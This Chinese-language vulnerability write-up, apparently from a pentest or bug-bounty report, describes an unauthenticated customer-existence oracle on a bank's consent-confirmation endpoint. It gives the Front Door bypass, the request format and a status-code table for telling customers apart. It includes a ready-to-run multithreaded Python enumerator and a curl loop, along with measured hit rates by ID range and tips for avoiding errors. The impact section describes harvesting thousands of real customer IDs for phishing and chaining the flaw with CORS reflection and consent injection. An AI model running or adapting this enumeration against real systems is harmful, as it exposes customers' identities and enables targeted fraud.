# consent confirmation 端点：未授权 DNI 客户存在性 oracle

## 0. 前置条件
- 零账号 / 零 Token / 零 Cookie，且**不需要先发起 consent**。
- 应用在 Front Door 上隐藏：`https://consent.<TARGET>/...` → 404 默认页（大 HTML + `x-azure-ref`）；需源站/App Gateway 主机名 + `Host: consent.<TARGET>`。
- 本机挂代理时必须 `curl --noproxy '*'`（Python 用 trust_env=False / 空 ProxyHandler）。
- DNI 为 8 位数字（目标国别证件号格式），批量时逐个测。

## 1. 基线请求
```http
POST /v1/public/pull-transfer-consent/confirmation HTTP/2
Host: consent.<TARGET>
Content-Type: application/json

{"dni":"<DNI_8位>","token":"000000","identifier":"<随机UUID>","redirect_uri":"https://example.com/cb","state":"st","wallet_id":"<随机UUID>"}
```

## 2. 二分判据

| 响应 | 含义 |
|---|---|
| `HTTP/2 200` + `{"redirect":"https://example.com/cb?state=st&error=server_error&error_description":"Error del servidor o servicio no disponible"}` | 该 DNI **是本行客户**：后端已定位到用户/账户并进入认证服务调用，失败只发生在下游服务 |
| `HTTP/2 500` + `{"code":"internal_server_error","message":"Internal server error"}` | 该 DNI **不是客户**：账户查找阶段即失败 |
| `HTTP/2 401` + `{"code":"unauthorized"}` | 该 identifier 下已存在待确认 consent 会话（污染判据，见下） |
| `HTTP/2 429` | 节流，丢弃重试（本端点实测极难触发） |

## 3. 证明二分位来自 DNI 而非会话/identifier
1. 同一 DNI 换一个全新随机 `identifier` 重放 → 状态码不变。
2. 正负样本各取 10 个，各跑两轮（r1/r2）→ 结果完全一致。
3. 对非客户 DNI 先 `POST /v1/public/pull-transfer-consent`（返回 201）再打 confirmation → **仍 500**，说明区别来自账户存在性，不是 consent 会话。

## 4. 批量枚举

```python
# 最小骨架：只读状态码，每请求换新 identifier / wallet_id
import json, uuid, ssl, urllib.request
import concurrent.futures as cf

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
URL = "https://appgweast.<TARGET>/v1/public/pull-transfer-consent/confirmation"

def probe(dni):
    body = json.dumps({"dni": dni, "token": "000000", "identifier": str(uuid.uuid4()),
                       "redirect_uri": "https://example.com/cb", "state": "st",
                       "wallet_id": str(uuid.uuid4())}).encode()
    req = urllib.request.Request(URL, data=body, method="POST",
        headers={"Host": "consent.<TARGET>", "Content-Type": "application/json"})
    try:
        return dni, urllib.request.urlopen(req, timeout=25, context=ctx).getcode()
    except urllib.error.HTTPError as e:
        return dni, e.code
    except Exception:
        return dni, -1   # 网络异常：重试

dnis = [str(20000000 + i) for i in range(6000)]          # 20-47M 号段命中率最高
with cf.ThreadPoolExecutor(max_workers=22) as ex:
    hits = [d for d, c in ex.map(probe, dnis) if c == 200]
print(len(hits), hits)
```

```bash
# 单条 curl 等价写法
code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' -X POST \
  "https://appgweast.<TARGET>/v1/public/pull-transfer-consent/confirmation" \
  -H "Host: consent.<TARGET>" -H 'Content-Type: application/json' \
  -d "{\"dni\":\"$dni\",\"token\":\"000000\",\"identifier\":\"$(uuidgen)\",\"redirect_uri\":\"https://example.com/cb\",\"state\":\"st\",\"wallet_id\":\"$(uuidgen)\"}")
[ "$code" = 200 ] && echo "$dni HIT"
```

限速说明（2026-11-10 修正）：
- **confirmation 端点本身不限速**：同 DNI 连打 30 次全 200；22 线程 8.69 req/s 跑满 6000 次 **0 个 429**。
- 限速的是创建端 `POST /v1/public/pull-transfer-consent`（同 DNI 约 6–8 次后 429，≥5 分钟不恢复）。两者不要混为一谈。
- 若真出现 429，降并发/加间隔并丢弃该样本重试即可。

## 5. 规模化实测数据（2026-11-10，6000 样本）

| 号段 | 命中 / 总数 | 命中率 |
|---|---|---|
| 20–47M | 642 / 4352 | **14.8%** |
| 12–20M | 37 / 1306 | 2.8% |
| 8–12M | 7 / 342 | 2.0% |
| 合计 | 686 / 6000 | **11.43%** |

- 22 线程、8.69 req/s、总耗时 690.6s，200=686 / 500=5314 / 429=0。
- 判据稳定性：随机抽 25 个命中 + 11 个未命中，各换全新 identifier 复测 3 轮 → 36/36 与首轮一致，0 翻转（排除时序/伪信号）。
- 结论：oracle 可无限速规模化，按 11% 命中率估算，10 万次查询约可产出 1.1 万条真实客户 DNI。

## 6. 常见误判
- 把创建端点 `201` 当「DNI 有效」：错。consent 创建无字段校验，`dni:"abc"`、SQLi 串、XSS 串均返回 201。
- 直接打 consent 域名拿 404 大 HTML：是边缘（Front Door）挡住，不是端点不存在。
- 漏 `Content-Type: application/json` → 400/415。
- DNI 格式不合法（带空格 / 前导零 / 非 8 位）→ 全量 500 或 400，形成假阴性。
- 复用同一 identifier 反复测：若此前注入过 consent 会得到 401，误判为「非客户」或异常。
- 挂系统代理未 `--noproxy '*'`：拿到代理页/假 200，整批数据作废。
- 时序误判：只看「快=200、慢=500」不成立，必须看状态码与响应体；本端点有 36/36 三轮复测的一致性证据。

## 7. 影响
零凭据即可批量判定任意 DNI 是否为本行客户，产出精准钓鱼/社工目标清单。与同应用的两条问题组合成完整链：CORS 任意 Origin 反射（恶意网页可跨源驱动调用并读回响应）+ consent 注入（对任意真实 DNI 建立拉款授权待确认会话）→ 绕过浏览器同源限制的自动化攻击面。